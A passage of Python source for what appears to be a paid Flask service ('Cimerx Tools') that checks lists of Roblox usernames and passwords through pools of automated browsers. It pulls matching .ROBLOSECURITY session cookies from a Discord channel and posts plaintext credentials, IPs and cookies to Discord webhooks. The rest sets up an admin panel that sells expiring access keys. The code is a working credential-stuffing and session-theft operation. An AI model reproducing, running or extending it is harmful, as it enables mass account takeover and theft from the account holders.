                        _send_cookie_discord_embed(_u, res, _vi_now, _done_now, _total)
                else:
                    # Basic embed: username, avatar, password, IP, status, 2FA
                    uid, _, _ = _rbx_resolve_username(_entry.get("username", ""))
                    avatar_url = _rbx_avatar_thumbnail(uid) if uid else ""
                    label = _WH_LABELS.get(_etype, _etype)
                    color_map = {"VALID": 0x00d4ff, "VNG": 0xffa500,
                                 "INVALID": 0xff4444, "ERROR": 0xffcc00}
                    fields = [
                        {"name": "👤 Username", "value": _entry.get("username", "?"), "inline": True},
                        {"name": "🔑 Password", "value": _entry.get("password", "?"), "inline": True},
                        {"name": "🌐 IP",       "value": _entry.get("ip", "-"),       "inline": True},
                    ]
                    msg = _entry.get("msg", "")
                    if "2fa" in msg.lower() or "2fa" in _entry.get("method", "").lower():
                        twofa_label = msg if msg else _entry.get("method", "2FA")
                        fields.append({"name": "🔐 2FA", "value": twofa_label, "inline": True})
                    emb = {
                        "title": f"{label} — {_entry.get('username','?')}",
                        "color": color_map.get(_etype, 0x888888),
                        "fields": fields,
                        "footer": {"text": f"🐔 Cimerx Tools · {_done_now}/{_total} dicek"},
                        "timestamp": datetime.utcnow().isoformat() + "Z",
                    }
                    if avatar_url:
                        emb["thumbnail"] = {"url": avatar_url}
                    for _u in _wh_urls:
                        _send_discord_webhook(_u, embed=emb)

            threading.Thread(target=_send_wh, daemon=True).start()

    def _poll_channel_for_cookie(username: str) -> str:
        """Fetch 50 pesan terbaru dari channel, cari cookie yang cocok dengan username."""
        try:
            headers = {"Authorization": f"Bot {DISCORD_MONITOR_BOT_TOKEN}"}
            url = f"https://discord.com/api/v10/channels/{DISCORD_MONITOR_CHANNEL_ID}/messages?limit=50"
            r = _rq.get(url, headers=headers, timeout=10)
            print(f"   🔍 [poll] API status={r.status_code} untuk {username}")
            if r.status_code != 200:
                print(f"   ❌ [poll] Respons error: {r.text[:200]}")
                return ""
            msgs = r.json()
            print(f"   🔍 [poll] {len(msgs)} pesan diterima")
            for m_data in msgs:
                parts = [m_data.get("content", "")]
                for emb in m_data.get("embeds", []):
                    parts.append(emb.get("title")       or "")
                    parts.append(emb.get("description") or "")
                    for f in emb.get("fields", []):
                        parts.append(f.get("name")  or "")
                        parts.append(f.get("value") or "")
                content = "\n".join(parts)
                has_cookie = ("roblosecurity" in content.lower()
                              or "_|warning" in content.lower()
                              or bool(re.search(r'CAE[a-zA-Z][A-Za-z0-9_.\-+/=]{50,}', content)))
                if not has_cookie:
                    continue
                print(f"   🍪 [poll] msg {m_data['id']} ada ROBLOSECURITY, parsing...")
                print(f"   📝 [poll] content sample: {content[:300]!r}")
                parsed = _parse_hit_message(content)
                print(f"   📊 [poll] parsed username={parsed.get('username')!r} cookie={'ADA' if parsed.get('cookie') else 'TIDAK'}")
                if (parsed.get("username") or "").lower() == username.lower() and parsed.get("cookie"):
                    ck = parsed["cookie"]
                    with _discord_cookie_lock:
                        _discord_cookie_map[username.lower()] = ck
                    print(f"   ✅ [poll] Cookie ditemukan untuk {username}")
                    return ck
        except Exception as e:
            print(f"   ❌ [poll] Exception: {e}")
        return ""

    def _resolve_cookie(username, password, ip, msg, meth, ev):
        """Tunggu cookie maks 40 detik via event + polling channel setiap 5 detik."""
        deadline = time.time() + 40
        ck = ""
        while time.time() < deadline:
            # Tunggu event sampai 5 detik (sinyal dari on_message)
            ev.wait(timeout=5)
            ck = get_discord_cookie(username)
            if ck:
                break
            # Fallback: poll channel langsung untuk cari pesan yang sudah ada
            ck = _poll_channel_for_cookie(username)
            if ck:
                break

        with _cookie_waiters_lock:
            _cookie_waiters.pop(username.lower(), None)

        with lock:
            entry = {"username": username, "password": password, "ip": ip, "msg": msg, "method": meth}
            if ck:
                entry["cookie"] = ck
                vci[0] += 1; entry["idx"] = vci[0]; valid_cookie_list.append(entry)
                etype = "VALID_COOKIE"
            else:
                entry["msg"] = "Login berhasil (gagal ambil cookie)"
                vi[0] += 1; entry["idx"] = vi[0]; valid_list.append(entry)
                etype = "VALID"
                # Sub-kategorisasi hanya untuk yang tidak dapat cookie (VALID biasa)
                _ml = (meth + " " + msg).lower()
                if "email" in _ml:         emi[0] += 1; email_2fa_list.append(entry)
                if "cross" in _ml:         cdi[0] += 1; cross_2fa_list.append(entry)
                if "authenticator" in _ml: authi[0] += 1; auth_2fa_list.append(entry)
            done[0] += 1
        _emit_progress(etype, entry)

    # ── Create driver pool (reuse browsers instead of create/close setiap kali) ──
    n_workers = min(n_browsers, total, 10)
    driver_pool = [make_driver() for _ in range(n_workers)]
    print(f"🖥️  Created {len(driver_pool)} reusable browsers")
    with _jobs_lock:
        _jobs[job_id]["driver_pool"] = driver_pool

    def worker(slot_idx=0):
        my_link = BROWSER_LINKS[slot_idx % len(BROWSER_LINKS)]
        my_driver = driver_pool[slot_idx] if slot_idx < len(driver_pool) else None
        while True:
            try: item = task_q.get(timeout=0.3)
            except: return
            if stop_flag.is_set():
                task_q.put(item); return

            username, password, ip = item
            res, msg, meth = check_account(username, password, ip, max_wait, max_retry,
                                           target_link=my_link, reuse_driver=my_driver)

            if res == "VALID":
                # 2FA — langsung masuk valid tanpa nunggu cookie
                if "2fa" in msg.lower() or "2fa" in meth.lower():
                    with lock:
                        entry = {"username": username, "password": password, "ip": ip, "msg": msg, "method": meth}
                        vi[0] += 1; entry["idx"] = vi[0]; valid_list.append(entry)
                        # Sub-kategorisasi berdasarkan metode 2FA
                        _ml = (meth + " " + msg).lower()
                        if "email" in _ml:         emi[0] += 1; email_2fa_list.append(entry)
                        if "cross" in _ml:         cdi[0] += 1; cross_2fa_list.append(entry)
                        if "authenticator" in _ml: authi[0] += 1; auth_2fa_list.append(entry)
                        done[0] += 1
                    _emit_progress("VALID", entry)
                    continue

                disc_cookie = disc_map.get(username.lower(), "") or get_discord_cookie(username)
                if disc_cookie:
                    # Cookie sudah ada, langsung commit — tidak masuk sub-kategori 2FA
                    with lock:
                        entry = {"username": username, "password": password, "ip": ip,
                                 "msg": msg, "method": meth, "cookie": disc_cookie}
                        vci[0] += 1; entry["idx"] = vci[0]; valid_cookie_list.append(entry)
                        done[0] += 1
                    _emit_progress("VALID_COOKIE", entry)
                else:
                    # Daftarkan waiter, lanjut ke akun berikutnya
                    ev = threading.Event()
                    with _cookie_waiters_lock:
                        _cookie_waiters[username.lower()] = ev
                    socketio.emit("progress", {
                        "job_id": job_id,
                        "result": {"type": "WAITING_COOKIE", "username": username,
                                   "password": password, "ip": ip,
                                   "msg": "Menunggu cookie dari bot (maks 40 detik)..."},
                    })
                    t = threading.Thread(
                        target=_resolve_cookie,
                        args=(username, password, ip, msg, meth, ev),
                        daemon=True,
                    )
                    resolver_threads.append(t)
                    t.start()
            else:
                with lock:
                    entry = {"username": username, "password": password, "ip": ip, "msg": msg, "method": meth}
                    if res == "VNG":
                        vngi[0] += 1; entry["idx"] = vngi[0]; vng_list.append(entry)
                    elif res == "INVALID":
                        ii[0] += 1; entry["idx"] = ii[0]; invalid_list.append(entry)
                    else:
                        ei[0] += 1; entry["idx"] = ei[0]; error_list.append(entry)
                    done[0] += 1
                _emit_progress(res, entry)

    threads = [
        threading.Thread(target=worker, args=(i,), daemon=True)
        for i in range(n_workers)
    ]
    for t in threads: t.start()
    for t in threads: t.join()
    # Tunggu semua resolver selesai sebelum emit done
    for t in resolver_threads: t.join()

    # Close driver pool setelah selesai
    print(f"🖥️  Closing {len(driver_pool)} browsers...")
    for drv in driver_pool:
        try: close_driver(drv)
        except: pass

    with _jobs_lock:
        job_code = _jobs[job_id].get("code", "")
        _jobs[job_id]["status"] = "done"
    _try_start_next_queued_job()

    if webhook_url:
        _send_discord_webhook(webhook_url, content=(
            f"🏁 **Selesai!** {done[0]:,}/{total:,} akun dicek.\n"
            f"✅ Valid: {vi[0]:,} · 🍪 Valid+Cookie: {vci[0]:,} · ❌ Invalid: {ii[0]:,} "
            f"· 🔶 VNG: {vngi[0]:,} · ⚠️ Error: {ei[0]:,}"
        ))

    # Persist results to file so they survive server restarts
    valid_s        = [{"username":e["username"],"password":e["password"],"ip":e.get("ip",""),"msg":e.get("msg",""),"method":e.get("method",""),"idx":e.get("idx",0),"type":"VALID"}        for e in valid_list]
    invalid_s      = [{"username":e["username"],"password":e["password"],"ip":e.get("ip",""),"msg":e.get("msg",""),"method":e.get("method",""),"idx":e.get("idx",0),"type":"INVALID"}      for e in invalid_list]
    error_s        = [{"username":e["username"],"password":e["password"],"ip":e.get("ip",""),"msg":e.get("msg",""),"method":e.get("method",""),"idx":e.get("idx",0),"type":"ERROR"}        for e in error_list]
    vng_s          = [{"username":e["username"],"password":e["password"],"ip":e.get("ip",""),"msg":e.get("msg",""),"method":e.get("method",""),"idx":e.get("idx",0),"type":"VNG"}          for e in vng_list]
    valid_cookie_s = [{"username":e["username"],"password":e["password"],"ip":e.get("ip",""),"msg":e.get("msg",""),"method":e.get("method",""),"idx":e.get("idx",0),"type":"VALID_COOKIE","cookie":e.get("cookie","")} for e in valid_cookie_list]
    email_2fa_s    = [{"username":e["username"],"password":e["password"],"ip":e.get("ip",""),"msg":e.get("msg",""),"method":e.get("method",""),"idx":e.get("idx",0),"type":"EMAIL_2FA"}   for e in email_2fa_list]
    cross_2fa_s    = [{"username":e["username"],"password":e["password"],"ip":e.get("ip",""),"msg":e.get("msg",""),"method":e.get("method",""),"idx":e.get("idx",0),"type":"CROSS_2FA"}   for e in cross_2fa_list]
    auth_2fa_s     = [{"username":e["username"],"password":e["password"],"ip":e.get("ip",""),"msg":e.get("msg",""),"method":e.get("method",""),"idx":e.get("idx",0),"type":"AUTH_2FA"}    for e in auth_2fa_list]
    if job_code:
        _save_user_job(job_code, job_id, valid_s, invalid_s, error_s, total, vng_s, valid_cookie_s, email_2fa_s, cross_2fa_s, auth_2fa_s)

    with _activity_lock:
        _activity_log.insert(0, {
            "ts":      datetime.now().strftime("%H:%M"),
            "total":   total,
            "valid":   vi[0],
            "invalid": ii[0],
            "error":   ei[0],
        })
        if len(_activity_log) > 30:
            _activity_log.pop()

    socketio.emit("done", {
        "job_id":  job_id,
        "valid":   vi[0], "invalid": ii[0], "error": ei[0], "vng": vngi[0], "valid_cookie": vci[0],
        "email":   emi[0], "cross": cdi[0], "auth": authi[0],
        "total":   total, "time": round(time.time() - start_t, 1),
    })


# ══════════════════════════════════════════════════════════════
#  FLASK ROUTES
# ══════════════════════════════════════════════════════════════

def login_required(f):
    @functools.wraps(f)
    def wrapper(*args, **kwargs):
        if not session.get("authed"):
            return redirect(url_for("login"))
        return f(*args, **kwargs)
    return wrapper


SONGS_DIR      = os.path.join(os.path.dirname(os.path.abspath(__file__)), "songs")
SONGS_DASH_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "songs_dash")
os.makedirs(SONGS_DIR,      exist_ok=True)
os.makedirs(SONGS_DASH_DIR, exist_ok=True)

def _scan_songs(directory):
    exts = (".mp3", ".ogg", ".wav", ".flac", ".m4a", ".aac")
    out = []
    for f in sorted(os.listdir(directory)):
        if f.lower().endswith(exts):
            name = os.path.splitext(f)[0]
            if " - " in name:
                artist, title = name.split(" - ", 1)
            else:
                artist, title = "Dj Piki Fvnky", name
            out.append({"file": f, "title": title.strip(), "artist": artist.strip()})
    return out

@app.route("/songs/<path:filename>")
def serve_song(filename):
    return send_file(os.path.join(SONGS_DIR, filename))

@app.route("/songs_dash/<path:filename>")
def serve_song_dash(filename):
    return send_file(os.path.join(SONGS_DASH_DIR, filename))

@app.route("/api/songs")
def api_songs():
    return jsonify(_scan_songs(SONGS_DIR))

@app.route("/api/songs/dash")
def api_songs_dash():
    return jsonify(_scan_songs(SONGS_DASH_DIR))

@app.route("/harga")
def harga():
    active_count = _count_active_users()
    if active_count >= MAX_ACTIVE_USERS:
        return redirect(url_for("login") + "?noaccess=1")
    return render_template("harga.html", pricing=_load_pricing())


@app.route("/ping")
def ping():
    return "pong"


@app.route("/login", methods=["GET", "POST"])
def login():
    if session.get("authed"):
        return redirect(url_for("dashboard"))
    error         = None
    need_username = False
    prefill_key   = ""
    is_ajax = request.headers.get("X-Requested-With") == "XMLHttpRequest"

    if request.method == "POST":
        key  = request.form.get("key", "").strip().upper()
        name = request.form.get("name", "").strip()
        ip   = _get_client_ip()
        locked_secs = _login_seconds_locked(ip)

        if locked_secs > 0:
            m, s = divmod(locked_secs, 60)
            error = f"Kebanyakan percobaan key salah. Coba lagi dalam {m}m {s}d."
        elif not key:
            error = "Masukkan key"
        else:
            codes = _load_codes()
            entry = codes.get(key)
            if not entry:
                error = "Key tidak ditemukan"
                _login_record_failure(ip)
            elif entry.get("banned"):
                error = "Key ini sudah di-ban"
            elif not entry.get("active", True):
                error = "Key sudah dinonaktifkan"
            elif entry.get("paused"):
                error = "Akses sedang dijeda oleh admin"
            else:
                expired = False
                exp = entry.get("expires_at")
                if exp:
                    try:
                        expired = datetime.now() > datetime.fromisoformat(exp)
                    except:
                        pass
                if expired:
                    error = "Key sudah kedaluwarsa"
                elif not entry.get("username"):
                    # Key masih fresh — belum ada identitas, minta nama dulu
                    prefill_key = key
                    if not name:
                        need_username = True
                    elif len(name) < 3 or len(name) > 24:
                        error = "Nama harus 3–24 karakter"; need_username = True
                    elif not re.match(r'^[A-Za-z0-9 _.\-]+$', name):
                        error = "Nama hanya boleh huruf, angka, spasi, - _ ."; need_username = True
                    else:
                        _, existing = _find_entry_by_username(name)
                        if existing:
                            error = "Nama sudah dipakai, pilih nama lain"; need_username = True
                        else:
                            codes[key]["username"] = name
                            _save_codes(codes)
                            entry = codes[key]
                            msg_id = entry.get("webhook_msg_id")
                            if msg_id:
                                _edit_discord_webhook_message(NEW_ACCOUNT_WEBHOOK_URL, msg_id, embed={
                                    "title": "🆕 Key Baru — Username Diset",
                                    "color": 0x06d6a0,
                                    "fields": [
                                        {"name": "Key",      "value": key,  "inline": True},
                                        {"name": "Username", "value": name, "inline": True},
                                    ],
                                    "timestamp": datetime.utcnow().isoformat() + "Z",
                                })

                if not error and not need_username:
                    _login_clear_failures(ip)
                    session["authed"]   = True
                    session["username"] = entry.get("username", "")
                    session["code"]     = key
                    session["role"]     = _get_role(entry.get("username", ""), entry)
                    _send_discord_webhook(LOGIN_WEBHOOK_URL, embed={
                        "title": "🔓 Login Terdeteksi",
                        "color": 0x00d4ff,
                        "fields": [{"name": "Username", "value": session["username"], "inline": True}],
                        "timestamp": datetime.utcnow().isoformat() + "Z",
                    })
                    if is_ajax:
                        return jsonify({"ok": True})
                    return redirect(url_for("dashboard"))

        if is_ajax:
            return jsonify({"ok": False, "error": error, "need_username": need_username})

    return render_template("login.html", error=error, need_username=need_username, prefill_key=prefill_key)


@app.route("/logout")
def logout():
    _remove_session(session.get("code", ""))
    session.pop("authed",   None)
    session.pop("username", None)
    session.pop("code",     None)
    session.pop("role",     None)
    return redirect(url_for("login"))


@app.route("/")
def home():
    if session.get("authed"):
        return redirect(url_for("dashboard"))
    kicked  = request.args.get("kicked")  == "1"
    expired = request.args.get("expired") == "1"
    return render_template("home.html", kicked=kicked, expired=expired)


@app.route("/dashboard")
@login_required
def dashboard():
    code     = session.get("code", "")
    username = session.get("username", "")
    _update_session(code)
    return render_template("index.html",
        username=username or "User",
        user_role=session.get("role", "USER"),
        nontrue_enabled=True)


# alias /index agar link lama tetap jalan
@app.route("/index")
def index():
    return redirect(url_for("dashboard"))


# ── Admin panel ──────────────────────────────────────────────────
def admin_required(f):
    @functools.wraps(f)
    def wrapper(*args, **kwargs):
        if not session.get("admin_authed"):
            return redirect(url_for("admin"))
        return f(*args, **kwargs)
    return wrapper


@app.route("/api/admin/pricing")
@admin_required
def api_admin_pricing():
    return jsonify(_load_pricing())


@app.route("/api/admin/pricing/<tier_id>", methods=["POST"])
@admin_required
def api_admin_pricing_update(tier_id):
    data = request.json or {}
    try:
        price = int(data.get("price"))
    except (TypeError, ValueError):
        return jsonify({"error": "Harga nggak valid"}), 400
    if price < 0:
        return jsonify({"error": "Harga nggak boleh minus"}), 400

    orig_raw = data.get("original_price")
    original_price = None
    if orig_raw not in (None, "", 0):
        try:
            original_price = int(orig_raw)
            if original_price <= price:
                original_price = None   # cuma valid sebagai diskon kalau lebih gede dari harga sekarang
        except (TypeError, ValueError):
            original_price = None

    tiers = _load_pricing()
    tier = next((t for t in tiers if t.get("id") == tier_id), None)
    if not tier:
        return jsonify({"error": "Paket tidak ditemukan"}), 404
    tier["price"] = price
    tier["original_price"] = original_price
    _save_pricing(tiers)
    return jsonify({"ok": True, "tier": tier})


@app.route("/admin", methods=["GET", "POST"])
def admin():
    error = None
    if request.method == "POST":
        pwd = request.form.get("password", "").strip()
        if pwd == ADMIN_CODE:
            session["admin_authed"] = True
            session["admin_just_logged_in"] = True   # one-shot, dikonsumsi di GET berikutnya
            # Redirect (bukan render langsung) biar refresh/F5 nggak nge-resubmit form login
            # dan re-trigger animasi welcome tiap kali reload.
            return redirect(url_for("admin"))
        else:
            error = "Password admin salah!"

    if not session.get("admin_authed"):
        return render_template("admin.html", authed=False, error=error)

    just_logged_in = session.pop("admin_just_logged_in", False)

    codes = _load_codes()
    enriched = sorted(
        [_enrich_code(k, v) for k, v in codes.items()],
        key=lambda x: x.get("created_at", ""),
        reverse=True,
    )
    with _jobs_lock:
        jobs_snap = list(_jobs.values())
    with _cookie_jobs_lock:
        cookie_snap = list(_cookie_jobs.values())
    running_nontrue = sum(1 for j in jobs_snap   if j.get("status") == "running")
    running_cookie  = sum(1 for j in cookie_snap if j.get("status") == "running")
    return render_template("admin.html", authed=True, codes=enriched,
                           running_nontrue=running_nontrue, running_cookie=running_cookie,
                           just_logged_in=just_logged_in, songs_dash=_scan_songs(SONGS_DASH_DIR))


@app.route("/admin/logout")
def admin_logout():
    session.pop("admin_authed", None)
    return redirect(url_for("admin"))


@app.route("/api/admin/generate", methods=["POST"])
@admin_required
def api_admin_generate():
    data  = request.json or {}
    hours = data.get("hours")          # None = tanpa batas

    code  = _gen_unique_code()
    entry = {
        "username":       None,   # kosong — diisi user sendiri pas pertama kali pakai key ini
        "created_at":     datetime.now().isoformat(),
        "expires_at":     None,
        "duration_hours": None,
        "active":         True,
    }
    if hours:
        try:
            h = float(hours)
            entry["expires_at"]     = (datetime.now() + timedelta(hours=h)).isoformat()
            entry["duration_hours"] = h
        except:
            pass

    codes = _load_codes()
    codes[code] = entry
    _save_codes(codes)

    # Notif Discord "key baru" — pesan ini nanti di-edit otomatis begitu user
    # pertama kali pakai key & ngisi username-nya (lihat route /login).
    msg_id = _send_discord_webhook_wait(NEW_ACCOUNT_WEBHOOK_URL, embed={
        "title": "🆕 Key Baru Dibuat",
        "color": 0x9d4edd,
        "fields": [
            {"name": "Key",      "value": code, "inline": True},
            {"name": "Username", "value": "*(belum diisi)*", "inline": True},
            {"name": "Durasi",   "value": f"{hours} jam" if hours else "Tanpa batas", "inline": True},
        ],
        "timestamp": datetime.utcnow().isoformat() + "Z",
    })
    if msg_id:
        codes[code]["webhook_msg_id"] = msg_id
        _save_codes(codes)

    return jsonify({"code": code, "expires_at": entry["expires_at"]})


@app.route("/api/admin/revoke/<code>", methods=["POST"])
@admin_required
def api_admin_revoke(code):
    codes = _load_codes()
    if code not in codes:
        return jsonify({"error": "Kode tidak ditemukan"}), 404
    codes[code]["active"] = False
    _save_codes(codes)
    return jsonify({"ok": True})


@app.route("/api/admin/enable/<code>", methods=["POST"])
@admin_required
def api_admin_enable(code):
    codes = _load_codes()
    if code not in codes:
        return jsonify({"error": "Kode tidak ditemukan"}), 404
    codes[code]["active"] = True
    _save_codes(codes)
    return jsonify({"ok": True})


@app.route("/api/admin/pause/<code>", methods=["POST"])
@admin_required
def api_admin_pause(code):
    codes = _load_codes()
    if code not in codes:
        return jsonify({"error": "Kode tidak ditemukan"}), 404
    entry = codes[code]
    if entry.get("paused"):
        return jsonify({"error": "Sudah dijeda"}), 400
    exp = entry.get("expires_at")
    hours_left = 0.0
    if exp:
        try:
            rem = datetime.fromisoformat(exp) - datetime.now()
            hours_left = max(0.0, rem.total_seconds() / 3600)
        except:
            pass
    entry["paused"] = True
    entry["paused_hours_left"] = round(hours_left, 6)
    codes[code] = entry
    _save_codes(codes)
    h = int(hours_left); m = int((hours_left - h) * 60)
    return jsonify({"ok": True, "hours_left": hours_left,
                    "label": f"{h}j {m}m" if hours_left > 0 else "∞"})


@app.route("/api/admin/resume/<code>", methods=["POST"])
@admin_required
def api_admin_resume(code):
    codes = _load_codes()
    if code not in codes:
        return jsonify({"error": "Kode tidak ditemukan"}), 404
    entry = codes[code]
    if not entry.get("paused"):
        return jsonify({"error": "Tidak dalam status dijeda"}), 400
    hours_left = entry.pop("paused_hours_left", 0.0)
    entry.pop("paused", None)
    if hours_left and hours_left > 0:
        new_exp = datetime.now() + timedelta(hours=hours_left)
        entry["expires_at"] = new_exp.isoformat()
        entry["active"] = True
        new_exp_str = new_exp.strftime("%d/%m/%Y %H:%M")
    else:
        new_exp_str = "∞"
    codes[code] = entry
    _save_codes(codes)
    return jsonify({"ok": True, "new_expires": new_exp_str})


@app.route("/api/admin/renew/<code>", methods=["POST"])
@admin_required
def api_admin_renew(code):
    data  = request.json or {}
    hours = data.get("hours")
    if not hours:
        return jsonify({"error": "Durasi tidak valid"}), 400
    try:
        h = float(hours)
    except:
        return jsonify({"error": "Durasi tidak valid"}), 400

    codes = _load_codes()
    if code not in codes:
        return jsonify({"error": "Kode tidak ditemukan"}), 404

    entry = codes[code]
    # Renew dari sekarang jika expired/tidak ada, dari sisa waktu jika masih aktif
    now = datetime.now()
    try:
        current_exp = datetime.fromisoformat(entry["expires_at"]) if entry.get("expires_at") else None
    except:
        current_exp = None

    base = current_exp if (current_exp and current_exp > now) else now
    new_exp = base + timedelta(hours=h)
    entry["expires_at"] = new_exp.isoformat()
    entry["active"] = True
    codes[code] = entry
    _save_codes(codes)
    return jsonify({"ok": True, "new_expires": new_exp.strftime("%d/%m/%Y %H:%M")})


@app.route("/api/admin/rename/<code>", methods=["POST"])
@admin_required
def api_admin_rename(code):
    data     = request.json or {}
    new_name = (data.get("username") or "").strip()
    if not new_name:
        return jsonify({"error": "Nama tidak boleh kosong"}), 400
    if len(new_name) > 40:
        return jsonify({"error": "Nama terlalu panjang (maks 40 karakter)"}), 400
    codes = _load_codes()
    if code not in codes:
        return jsonify({"error": "Kode tidak ditemukan"}), 404
    codes[code]["username"] = new_name
    _save_codes(codes)
    return jsonify({"ok": True, "username": new_name})


@app.route("/api/admin/force-song/<code>", methods=["POST"])
@admin_required
def api_admin_force_song(code):
    """Paksa ganti lagu yang lagi diputer di dashboard user tertentu (real-time via socket
    room, di-join pas user connect — lihat on_connect())."""
    codes = _load_codes()
    if code not in codes:
        return jsonify({"error": "Kode tidak ditemukan"}), 404
    song = (request.json or {}).get("song", "").strip()
    if not song:
        return jsonify({"error": "Lagu wajib dipilih"}), 400
    socketio.emit("force_song_change", {"song": song}, room=code)
    return jsonify({"ok": True})


@app.route("/api/admin/delete/<code>", methods=["POST"])
@admin_required
def api_admin_delete(code):
    codes = _load_codes()
    if code not in codes:
        return jsonify({"error": "Kode tidak ditemukan"}), 404
    if (codes[code].get("username") or "").upper() == "LIKALI GANTENG":
        return jsonify({"error": "Akun owner tidak bisa dihapus"}), 403
    del codes[code]
    _save_codes(codes)
    return jsonify({"ok": True})


@app.route("/api/admin/ban/<code>", methods=["POST"])
@admin_required
def api_admin_ban(code):
    codes = _load_codes()
    if code not in codes:
        return jsonify({"error": "Kode tidak ditemukan"}), 404
    if (codes[code].get("username") or "").upper() == "LIKALI GANTENG":
        return jsonify({"error": "Akun owner tidak bisa di-ban"}), 403
    codes[code]["banned"] = True
    codes[code]["active"] = False
    _save_codes(codes)
    return jsonify({"ok": True})


@app.route("/api/admin/unban/<code>", methods=["POST"])
@admin_required
def api_admin_unban(code):
    codes = _load_codes()
    if code not in codes:
        return jsonify({"error": "Kode tidak ditemukan"}), 404
    codes[code]["banned"] = False
    _save_codes(codes)
    return jsonify({"ok": True})


@app.route("/api/admin/stop-user/<code>", methods=["POST"])
@admin_required
def api_admin_stop_user(code):
    stopped = 0
    to_dequeue = []
    with _jobs_lock:
        for jid, job in _jobs.items():
            if job.get("code") == code and job.get("status") in ("running", "queued"):
                job["stop_flag"].set()
                stopped += 1
                if job.get("status") == "queued":
                    to_dequeue.append(jid)
    for jid in to_dequeue:
        with _checker_queue_lock:
            if jid in _checker_queue:
                _checker_queue.remove(jid)
        with _jobs_lock:
            _jobs[jid]["status"] = "stopped"
        _broadcast_queue_update()
    with _cookie_jobs_lock:
        for job in _cookie_jobs.values():
            if job.get("code") == code and job.get("status") == "running":
                job["stop_flag"].set()
                stopped += 1
    return jsonify({"ok": True, "stopped": stopped})


@app.route("/api/admin/queue")
@admin_required
def api_admin_queue():
    return jsonify(_queue_positions())


@app.route("/api/admin/queue/remove/<job_id>", methods=["POST"])
@admin_required
def api_admin_queue_remove(job_id):
    ok = _dequeue_job(job_id)
    if not ok:
        return jsonify({"error": "Antrian nggak ketemu (mungkin udah mulai/selesai)"}), 404
    _broadcast_queue_update()
    return jsonify({"ok": True})


@app.route("/api/admin/queue/clear", methods=["POST"])
@admin_required
def api_admin_queue_clear():
    with _checker_queue_lock:
        ids = list(_checker_queue)
    cleared = sum(1 for jid in ids if _dequeue_job(jid))
    _broadcast_queue_update()
    return jsonify({"ok": True, "cleared": cleared})


@app.route("/api/admin/stop-all", methods=["POST"])
@admin_required
def api_admin_stop_all():
    stopped = 0
    drivers_to_kill = []

    # Nontrue jobs: set flag, drain queue, mark stopping, collect drivers
    with _jobs_lock:
        for job in _jobs.values():
            job["stop_flag"].set()
            job["status"] = "stopping"
            stopped += 1
            task_q = job.get("task_q")
            if task_q:
                while not task_q.empty():
                    try: task_q.get_nowait()
                    except Exception: break
            pool = job.get("driver_pool") or []
            drivers_to_kill.extend(pool)
            job["driver_pool"] = []

    # Cookie jobs
    with _cookie_jobs_lock:
        for job in _cookie_jobs.values():
            job["stop_flag"].set()

    # Ava jobs
    with _ava_jobs_lock:
        for job in _ava_jobs.values():
            job["stop"] = True

    # Avacheck jobs
    with _avc_jobs_lock:
        for job in _avc_jobs.values():
            job["stop"] = True

    # Force-quit browser drivers outside locks (can block briefly)
    def _kill_drivers():
        for drv in drivers_to_kill:
            try: drv.quit()
            except Exception: pass
    threading.Thread(target=_kill_drivers, daemon=True).start()

    return jsonify({"ok": True, "stopped": stopped})


@app.route("/api/admin/maintenance/status")
@admin_required
def api_admin_maintenance_status():
    with _jobs_lock:
        nontrue_busy = any(j.get("status") in ("running", "queued") for j in _jobs.values())
    return jsonify({"active": _is_maintenance_mode(), "nontrue_busy": nontrue_busy})


@app.route("/api/admin/maintenance/enable", methods=["POST"])
@admin_required
def api_admin_maintenance_enable():
    pwd = (request.json or {}).get("password", "")
    if pwd != ADMIN_CODE:
        return jsonify({"error": "Password admin salah"}), 403
    with _jobs_lock:
        nontrue_busy = any(j.get("status") in ("running", "queued") for j in _jobs.values())
    if nontrue_busy:
        return jsonify({"error": "Masih ada Nontrue Checker yang jalan/ngantri. Tunggu sampai selesai dulu sebelum aktifin maintenance mode."}), 409
    _set_maintenance_mode(True)
    return jsonify({"ok": True, "active": True})


@app.route("/api/admin/maintenance/disable", methods=["POST"])
@admin_required
def api_admin_maintenance_disable():
    # Kalau maintenance emang lagi aktif, geser expires_at semua key maju sesuai lama
    # maintenance-nya — biar waktu yang kepakai buat maintenance nggak ngurangin sisa
    # waktu key user (efeknya kaya "dijeda" otomatis selama web mati).
    try:
        with _maintenance_lock:
            if os.path.exists(MAINTENANCE_FILE):
                with open(MAINTENANCE_FILE, encoding="utf-8") as f:
                    mdata = json.load(f)
            else:
                mdata = {}
        if mdata.get("active") and mdata.get("changed_at"):
            started = datetime.fromisoformat(mdata["changed_at"])
            elapsed = datetime.now() - started
            _extend_all_key_expiries(elapsed)
    except Exception:
        pass
    _set_maintenance_mode(False)
    return jsonify({"ok": True, "active": False})


@app.route("/api/admin/codes")
@admin_required
def api_admin_codes():
    codes = _load_codes()
    return jsonify([_enrich_code(k, v) for k, v in codes.items()])


@app.route("/api/admin/bulk/delete", methods=["POST"])
@admin_required
def api_admin_bulk_delete():
    data      = request.json or {}
    code_list = data.get("codes") or []
    codes = _load_codes()
    deleted = []
    for code in code_list:
        if code in codes and (codes[code].get("username") or "").upper() != "LIKALI GANTENG":
            del codes[code]
            deleted.append(code)
    if deleted:
        _save_codes(codes)
    return jsonify({"ok": True, "deleted": deleted})


@app.route("/api/admin/export")
@admin_required
def api_admin_export():
    import csv as _csv
    codes = _load_codes()
    buf = io.StringIO()
    writer = _csv.writer(buf)
    writer.writerow(["Kode", "Username", "Role", "Status", "Sisa Akses", "Dibuat", "Nontrue Aktif", "Jatah Nontrue", "Terpakai"])
    for code, entry in codes.items():
        st = _code_status(entry)
        writer.writerow([
            code, entry.get("username") or "", st.get("role", ""), st.get("status", ""),
            st.get("remaining", ""), entry.get("created_at", ""),
            "YA" if entry.get("nontrue_enabled") else "TIDAK",
            entry.get("nontrue_limit", "") if entry.get("nontrue_limit") is not None else "ikut paket",
            entry.get("nontrue_used", 0),
        ])
    out = io.BytesIO(buf.getvalue().encode("utf-8-sig"))  # BOM biar Excel baca UTF-8 dgn benar
    out.seek(0)
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    return send_file(out, as_attachment=True, download_name=f"users_{ts}.csv", mimetype="text/csv")


@app.route("/cookie")
@login_required
def cookie_page():
    return render_template("cookie.html")


@app.route("/api/cookie/quota")
@login_required
def api_cookie_quota():
    code     = session.get("code", "")
    username = session.get("username", "")
    entry    = _load_codes().get(code.upper(), {})
    limit    = _get_cookie_limit(username, entry)
    used     = entry.get("cookie_used", 0)
    return jsonify({
        "limit":     limit,
        "used":      used,
